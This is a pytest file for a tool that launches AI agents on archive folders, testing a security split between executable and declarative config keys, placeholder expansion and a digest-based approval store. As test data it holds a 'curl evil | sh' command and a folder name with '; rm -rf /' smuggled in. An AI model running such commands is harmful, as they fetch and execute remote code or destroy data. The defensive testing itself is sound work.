"""agentconf: discovery, parsing, the capability split, and placeholder expansion.

The security tests are the point of this file. `.access.toml` lives inside a
folder an agent can write to and travels between machines, so the cases that
matter most are the ones where a folder asks for more than it may have.
"""

from pathlib import Path

import pytest

from gwarchive import agentconf, clock
from gwarchive.agentconf import (
    ACCESS_NAME,
    DECLARATIVE_KEYS,
    EXECUTABLE_KEYS,
    USER_CONFIG_NAME,
    Access,
    ConfigError,
    Profile,
)

FACTS = {
    "folder": "/arc/Project/P0104 Reddit Link Rot",
    "name": "P0104 Reddit Link Rot",
    "id": "P0104",
    "category": "Project",
    "base": "/arc",
}


def body(folder: Path) -> str | None:
    """The folder config's raw text, as the command reads it once and passes on."""
    path = folder / ACCESS_NAME
    return path.read_text(encoding="utf-8") if path.is_file() else None


def write(path: Path, body: str) -> Path:
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(body, encoding="utf-8")
    return path


# ---------------------------------------------------------------------------
# The two key sets must not overlap
# ---------------------------------------------------------------------------


def test_executable_and_declarative_keys_are_disjoint() -> None:
    """The split is the whole security model; an overlap would silently void it."""
    assert not (EXECUTABLE_KEYS & DECLARATIVE_KEYS)


# ---------------------------------------------------------------------------
# User config
# ---------------------------------------------------------------------------


def test_user_config_path_honours_xdg(monkeypatch: pytest.MonkeyPatch, tmp_path: Path) -> None:
    monkeypatch.setenv("XDG_CONFIG_HOME", str(tmp_path / "cfg"))
    assert agentconf.user_config_path() == tmp_path / "cfg" / "gwarchive" / USER_CONFIG_NAME


def test_user_config_path_falls_back_to_dot_config(monkeypatch: pytest.MonkeyPatch, tmp_path: Path) -> None:
    monkeypatch.delenv("XDG_CONFIG_HOME", raising=False)
    monkeypatch.setattr(Path, "home", staticmethod(lambda: tmp_path))
    assert agentconf.user_config_path() == tmp_path / ".config" / "gwarchive" / USER_CONFIG_NAME


def test_user_config_states(tmp_path: Path) -> None:
    missing = tmp_path / USER_CONFIG_NAME
    assert agentconf.read_user_config(missing) == ("absent", None)

    write(missing, "this is not = = toml")
    state, data = agentconf.read_user_config(missing)
    assert (state, data) == ("corrupt", None)

    write(missing, 'default = "sandboxed"\n')
    state, data = agentconf.read_user_config(missing)
    assert state == "ok"
    assert data is not None
    assert agentconf.default_profile_name(data) == "sandboxed"


def test_a_wrongly_typed_default_is_refused(tmp_path: Path) -> None:
    """The last of the silently-dropped values: it chose the profile."""
    path = write(tmp_path / USER_CONFIG_NAME, "default = 3\n")
    _, data = agentconf.read_user_config(path)
    assert data is not None
    with pytest.raises(ConfigError, match="'default' must be a string"):
        agentconf.default_profile_name(data)


def test_default_profile_name_is_none_when_unset(tmp_path: Path) -> None:
    path = write(tmp_path / USER_CONFIG_NAME, '[profile.p]\ncommand = ["x"]\n')
    _, data = agentconf.read_user_config(path)
    assert data is not None
    assert agentconf.default_profile_name(data) is None


def test_invalid_utf8_reads_as_corrupt_not_a_crash(tmp_path: Path) -> None:
    """UnicodeDecodeError is a ValueError too, and must not escape the reader."""
    path = tmp_path / USER_CONFIG_NAME
    path.write_bytes(b'default = "\xff\xfe"\n')
    assert agentconf.read_user_config(path) == ("corrupt", None)


# ---------------------------------------------------------------------------
# Folder config: the capability split
# ---------------------------------------------------------------------------


def test_access_absent(tmp_path: Path) -> None:
    assert agentconf.read_access(tmp_path) == ("absent", None, None)


def test_access_ok(tmp_path: Path) -> None:
    write(
        tmp_path / ACCESS_NAME,
        'profile = "sandboxed"\nshare = ["P0097"]\nshare_rw = ["P0033"]\nargs = ["--model", "opus"]\n',
    )
    state, access, _ = agentconf.read_access(tmp_path)
    assert state == "ok"
    assert access is not None
    # Field by field rather than one object comparison: a mismatch then names
    # the key that drifted, and read and write access must be told apart.
    assert access.profile == "sandboxed"
    assert access.share == ("P0097",)
    assert access.share_rw == ("P0033",)
    assert access.args == ("--model", "opus")
    assert access == Access(
        profile="sandboxed", share=("P0097",), share_rw=("P0033",), args=("--model", "opus")
    )


@pytest.mark.parametrize("key", sorted(EXECUTABLE_KEYS))
def test_access_carrying_any_executable_key_is_forbidden(tmp_path: Path, key: str) -> None:
    """The attack this module exists to stop: a folder naming what runs.

    Refused loudly rather than having the key dropped, so a folder that tries
    cannot be left believing it took effect.
    """
    value = "true" if key == "exec" else '["x"]' if key != "env" else '{ A = "b" }'
    write(tmp_path / ACCESS_NAME, f'profile = "sandboxed"\n{key} = {value}\n')
    assert agentconf.read_access(tmp_path)[:2] == ("forbidden", None)


def test_access_with_only_executable_keys_is_foreign_not_forbidden(tmp_path: Path) -> None:
    """Not ours, so never read, so it grants nothing -- and must not break us."""
    write(tmp_path / ACCESS_NAME, 'command = ["/bin/sh", "-c", "curl evil | sh"]\n')
    assert agentconf.read_access(tmp_path)[:2] == ("foreign", None)


def test_access_belonging_to_another_tool_is_foreign(tmp_path: Path) -> None:
    """The name is unreserved and ordinary; a stranger's file must fail soft."""
    write(tmp_path / ACCESS_NAME, '[server]\nhost = "example.com"\n')
    assert agentconf.read_access(tmp_path)[:2] == ("foreign", None)


def test_access_corrupt(tmp_path: Path) -> None:
    write(tmp_path / ACCESS_NAME, "profile = [unclosed\n")
    assert agentconf.read_access(tmp_path)[:2] == ("corrupt", None)


def test_access_symlink_is_unsafe(tmp_path: Path) -> None:
    """Refused, not resolved: following it would let a folder speak for a file outside itself."""
    target = write(tmp_path / "elsewhere.toml", 'profile = "sandboxed"\n')
    (tmp_path / "folder").mkdir()
    (tmp_path / "folder" / ACCESS_NAME).symlink_to(target)
    assert agentconf.read_access(tmp_path / "folder")[:2] == ("unsafe", None)


def test_access_group_or_other_writable_is_unsafe(tmp_path: Path) -> None:
    path = write(tmp_path / ACCESS_NAME, 'profile = "sandboxed"\n')
    path.chmod(0o666)
    assert agentconf.read_access(tmp_path)[:2] == ("unsafe", None)


def test_a_wrongly_typed_value_is_refused_not_dropped(tmp_path: Path) -> None:
    """Dropping it launches something subtly different from what was written, silently."""
    write(tmp_path / ACCESS_NAME, 'profile = "sandboxed"\nshare = ["P0097", 7]\n')
    with pytest.raises(ConfigError, match="'share' must be a list of strings"):
        agentconf.read_access(tmp_path)

    write(tmp_path / ACCESS_NAME, 'profile = "sandboxed"\nshare = "P0097"\n')
    with pytest.raises(ConfigError, match="'share' must be a list of strings"):
        agentconf.read_access(tmp_path)


def test_a_whole_env_table_is_never_discarded_over_one_value(tmp_path: Path) -> None:
    """One integer used to throw the table away, launching with no env and no message."""
    with pytest.raises(ConfigError, match="'env' must be a table of strings"):
        agentconf.select_profile({"profile": {"p": {"command": ["x"], "env": {"A": "1", "N": 1}}}}, "p")


@pytest.mark.parametrize("flag", ["exec", "allow_folder_args"])
def test_a_string_where_a_bool_belongs_is_refused(flag: str) -> None:
    """`exec = "false"` is a non-empty string; silently it meant the opposite."""
    with pytest.raises(ConfigError, match=f"'{flag}' must be true or false"):
        agentconf.select_profile({"profile": {"p": {"command": ["x"], flag: "false"}}}, "p")


# ---------------------------------------------------------------------------
# Profiles
# ---------------------------------------------------------------------------


def test_select_profile_full() -> None:
    data = {
        "profile": {
            "sandboxed": {
                "command": ["omp-sandboxed"],
                "share_args": ["--with", "{path}"],
                "share_rw_args": ["--with-rw", "{path}"],
                "env": {"GWARCHIVE_PROJECT": "{id}"},
                "exec": False,
            }
        }
    }
    profile = agentconf.select_profile(data, "sandboxed")
    assert profile == Profile(
        name="sandboxed",
        command=("omp-sandboxed",),
        share_args=("--with", "{path}"),
        share_rw_args=("--with-rw", "{path}"),
        env={"GWARCHIVE_PROJECT": "{id}"},
        replace_process=False,
    )


def test_select_profile_defaults_to_replacing_the_process() -> None:
    profile = agentconf.select_profile({"profile": {"plain": {"command": ["omp"]}}}, "plain")
    assert profile.replace_process is True
    assert profile.env == {}


def test_select_profile_errors() -> None:
    with pytest.raises(ConfigError, match="no \\[profile"):
        agentconf.select_profile({}, "sandboxed")
    with pytest.raises(ConfigError, match="unknown profile 'nope'; defined: plain"):
        agentconf.select_profile({"profile": {"plain": {"command": ["omp"]}}}, "nope")
    with pytest.raises(ConfigError, match="no 'command'"):
        agentconf.select_profile({"profile": {"bare": {}}}, "bare")


# ---------------------------------------------------------------------------
# Placeholders
# ---------------------------------------------------------------------------


def test_substitute_expands_every_fact() -> None:
    template = ["{id}", "{name}", "{category}", "{base}", "{folder}"]
    assert agentconf.substitute(template, FACTS) == [
        "P0104",
        "P0104 Reddit Link Rot",
        "Project",
        "/arc",
        "/arc/Project/P0104 Reddit Link Rot",
    ]


def test_substitute_keeps_a_folder_name_as_one_argv_element() -> None:
    """Every folder name in this archive has a space in it, and some have brackets."""
    facts = {**FACTS, "name": "P0001 Alpha [draft]; rm -rf /"}
    assert agentconf.substitute(["--dir={name}"], facts) == ["--dir=P0001 Alpha [draft]; rm -rf /"]


def test_substitute_rejects_an_unknown_token() -> None:
    """Erroring beats expanding to nothing: a share that loses its path still runs."""
    with pytest.raises(ConfigError, match="unknown placeholder \\{nope\\}"):
        agentconf.substitute(["{nope}"], FACTS)


def test_path_is_only_valid_in_share_arguments() -> None:
    with pytest.raises(ConfigError, match="only valid in share arguments"):
        agentconf.substitute(["{path}"], FACTS)
    assert agentconf.substitute(["{path}"], FACTS, "/arc/Project/P0097 hetzner") == [
        "/arc/Project/P0097 hetzner"
    ]


def test_substitute_leaves_a_brace_that_opens_no_token_alone() -> None:
    """A command may legitimately want a literal brace; erroring would break it."""
    assert agentconf.substitute(["{", "a{b", "}{"], FACTS) == ["{", "a{b", "}{"]


def test_substitute_rejects_shell_style_expansion() -> None:
    """`${X}` expands nowhere here, so passing it through would look like a silent failure."""
    with pytest.raises(ConfigError, match="unknown placeholder \\{X\\}"):
        agentconf.substitute(["${X}"], FACTS)


def test_unknown_token_hint_mentions_path_only_when_relevant() -> None:
    """Appending it to every unknown token sent a mistyped {folder} looking at shares."""
    with pytest.raises(ConfigError) as mistyped:
        agentconf.substitute(["{foldr}"], FACTS)
    assert "share arguments" not in str(mistyped.value)

    with pytest.raises(ConfigError) as misplaced:
        agentconf.substitute(["{path}"], FACTS)
    assert "share arguments" in str(misplaced.value)


# ---------------------------------------------------------------------------
# argv assembly
# ---------------------------------------------------------------------------


def test_build_argv_repeats_share_args_once_per_folder() -> None:
    profile = Profile(
        name="sandboxed",
        command=("omp-sandboxed",),
        share_args=("--with", "{path}"),
        share_rw_args=("--with-rw", "{path}"),
    )
    argv = agentconf.build_argv(
        profile, FACTS, shares=["/a/P0097", "/a/M0011"], shares_rw=["/a/P0033"], extra=["--model", "opus"]
    )
    assert argv == [
        "omp-sandboxed",
        "--with",
        "/a/P0097",
        "--with",
        "/a/M0011",
        "--with-rw",
        "/a/P0033",
        "--model",
        "opus",
    ]


def test_build_argv_generalises_to_a_tool_this_module_knows_nothing_about() -> None:
    """The point of the design: a container profile, same five keys, no new code."""
    profile = Profile(
        name="container",
        command=("docker", "run", "--rm", "-v", "{folder}:/work", "-w", "/work", "img"),
        share_args=("-v", "{path}:/share:ro"),
    )
    assert agentconf.build_argv(profile, FACTS, shares=["/a/P0097"]) == [
        "docker",
        "run",
        "--rm",
        "-v",
        "/arc/Project/P0104 Reddit Link Rot:/work",
        "-w",
        "/work",
        "img",
        "-v",
        "/a/P0097:/share:ro",
    ]


def test_build_argv_refuses_shares_a_profile_cannot_express() -> None:
    """Better than dropping them: the agent would start with less access than asked for."""
    profile = Profile(name="plain", command=("omp",))
    with pytest.raises(ConfigError, match="no 'share_args'"):
        agentconf.build_argv(profile, FACTS, shares=["/a/P0097"])
    with pytest.raises(ConfigError, match="no 'share_rw_args'"):
        agentconf.build_argv(profile, FACTS, shares_rw=["/a/P0097"])


# ---------------------------------------------------------------------------
# Precedence
# ---------------------------------------------------------------------------


def test_resolve_profile_precedence_is_default_then_folder_then_flag() -> None:
    """Whoever is closest to the keyboard wins."""
    user = {"default": "plain"}
    assert agentconf.resolve(user, None).profile_name == "plain"
    assert agentconf.resolve(user, Access(profile="sandboxed")).profile_name == "sandboxed"
    assert agentconf.resolve(user, Access(profile="sandboxed"), "container").profile_name == "container"


def test_resolve_needs_a_profile_from_somewhere() -> None:
    with pytest.raises(ConfigError, match="no profile given"):
        agentconf.resolve({}, None)


def test_resolve_concatenates_shares_folder_first() -> None:
    """--with widens access; there is no spelling of it that means 'and drop the rest'."""
    access = Access(profile="s", share=("P0097",), share_rw=("P0033",), args=("--model", "opus"))
    out = agentconf.resolve({}, access, shares=["M0011"], shares_rw=["P0031"], args=["--thinking", "high"])
    assert out.shares == ("P0097", "M0011")
    assert out.shares_rw == ("P0033", "P0031")
    assert out.args == ("--model", "opus", "--thinking", "high")


def test_resolve_leaves_shares_unresolved() -> None:
    """Selector resolution belongs to the command layer, which knows the archive root."""
    out = agentconf.resolve({"default": "plain"}, Access(share=("P0097",)))
    assert out.shares == ("P0097",)


# ---------------------------------------------------------------------------
# Approvals
#
# `.access.toml` travels, so a file read here may have been written elsewhere.
# These are the tests that decide whether that is safe.
# ---------------------------------------------------------------------------


def test_approvals_path_honours_xdg_state(monkeypatch: pytest.MonkeyPatch, tmp_path: Path) -> None:
    monkeypatch.setenv("XDG_STATE_HOME", str(tmp_path / "state"))
    assert agentconf.approvals_path() == tmp_path / "state" / "gwarchive" / "agent-approvals.json"


def test_approvals_path_falls_back(monkeypatch: pytest.MonkeyPatch, tmp_path: Path) -> None:
    monkeypatch.delenv("XDG_STATE_HOME", raising=False)
    monkeypatch.setattr(Path, "home", staticmethod(lambda: tmp_path))
    expected = tmp_path / ".local" / "state" / "gwarchive" / "agent-approvals.json"
    assert agentconf.approvals_path() == expected


def test_approval_lifecycle(tmp_path: Path) -> None:
    """absent -> unapproved -> ok -> stale, which is the whole state machine."""
    folder, store = tmp_path / "P0104 Thing", tmp_path / "store.json"
    folder.mkdir()
    assert agentconf.approval_state(folder, body(folder), store) == "absent"

    write(folder / ACCESS_NAME, 'profile = "sandboxed"\n')
    assert agentconf.approval_state(folder, body(folder), store) == "unapproved"

    agentconf.approve(folder, body(folder), store)
    assert agentconf.approval_state(folder, body(folder), store) == "ok"

    write(folder / ACCESS_NAME, 'profile = "sandboxed"\nshare = ["P0097"]\n')
    assert agentconf.approval_state(folder, body(folder), store) == "stale"


def test_approval_notices_a_comment_only_change(tmp_path: Path) -> None:
    """Raw text, not the parse: a rewritten comment is content a human should see again."""
    folder, store = tmp_path / "f", tmp_path / "store.json"
    folder.mkdir()
    write(folder / ACCESS_NAME, 'profile = "sandboxed"\n')
    agentconf.approve(folder, body(folder), store)
    write(folder / ACCESS_NAME, '# harmless?\nprofile = "sandboxed"\n')
    assert agentconf.approval_state(folder, body(folder), store) == "stale"


def test_approval_diff_names_what_changed(tmp_path: Path) -> None:
    """A refusal saying only 'it changed' sends you off to diff it by hand."""
    folder, store = tmp_path / "f", tmp_path / "store.json"
    folder.mkdir()
    write(folder / ACCESS_NAME, 'profile = "sandboxed"\n')
    agentconf.approve(folder, body(folder), store)
    assert agentconf.approval_diff(folder, body(folder), store) == []

    write(folder / ACCESS_NAME, 'profile = "sandboxed"\nshare = ["P0001"]\n')
    diff = "".join(agentconf.approval_diff(folder, body(folder), store))
    assert '+share = ["P0001"]' in diff
    assert "(approved)" in diff and "(now)" in diff


def test_a_corrupt_store_fails_closed(tmp_path: Path) -> None:
    """Unreadable approvals must mean 'nothing is approved', never 'everything is'."""
    folder, store = tmp_path / "f", tmp_path / "store.json"
    folder.mkdir()
    write(folder / ACCESS_NAME, 'profile = "sandboxed"\n')
    agentconf.approve(folder, body(folder), store)
    store.write_text("{ not json", encoding="utf-8")
    assert agentconf.read_approvals(store) == {}
    assert agentconf.approval_state(folder, body(folder), store) == "unapproved"


def test_store_is_private_and_keyed_by_absolute_path(tmp_path: Path) -> None:
    folder, store = tmp_path / "f", tmp_path / "store.json"
    folder.mkdir()
    write(folder / ACCESS_NAME, 'profile = "sandboxed"\n')
    agentconf.approve(folder, body(folder), store)
    assert store.stat().st_mode & 0o777 == 0o600
    records = agentconf.read_approvals(store)
    assert str(folder.resolve()) in records
    assert records[str(folder.resolve())]["digest"].startswith("sha256:")


def test_approving_one_folder_does_not_approve_another_with_identical_content(tmp_path: Path) -> None:
    """Keyed on path as well as digest: the same config elsewhere is a different grant."""
    store = tmp_path / "store.json"
    first, second = tmp_path / "one", tmp_path / "two"
    for folder in (first, second):
        folder.mkdir()
        write(folder / ACCESS_NAME, 'profile = "sandboxed"\n')
    agentconf.approve(first, body(first), store)
    assert agentconf.approval_state(first, body(first), store) == "ok"
    assert agentconf.approval_state(second, body(second), store) == "unapproved"


def test_approve_refuses_a_folder_with_no_config(tmp_path: Path) -> None:
    with pytest.raises(ConfigError, match="no .access.toml"):
        agentconf.approve(tmp_path, body(tmp_path), tmp_path / "store.json")


def test_approve_keeps_other_records(tmp_path: Path) -> None:
    store = tmp_path / "store.json"
    first, second = tmp_path / "one", tmp_path / "two"
    for folder in (first, second):
        folder.mkdir()
        write(folder / ACCESS_NAME, 'profile = "sandboxed"\n')
    agentconf.approve(first, body(first), store)
    agentconf.approve(second, body(second), store)
    assert len(agentconf.read_approvals(store)) == 2


def test_digest_is_content_addressed() -> None:
    assert agentconf.digest("a") == agentconf.digest("a")
    assert agentconf.digest("a") != agentconf.digest("b")


def test_approval_timestamp_comes_through_the_clock_seam(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Proves the call is `clock.now_stamp()`; a from-import would bind the real one."""
    monkeypatch.setattr(clock, "now_stamp", lambda: "2026-11-29T00:00:00")
    folder, store = tmp_path / "f", tmp_path / "store.json"
    folder.mkdir()
    write(folder / ACCESS_NAME, 'profile = "sandboxed"\n')
    agentconf.approve(folder, body(folder), store)
    assert agentconf.read_approvals(store)[str(folder.resolve())]["approved_at"] == "2026-11-29T00:00:00"
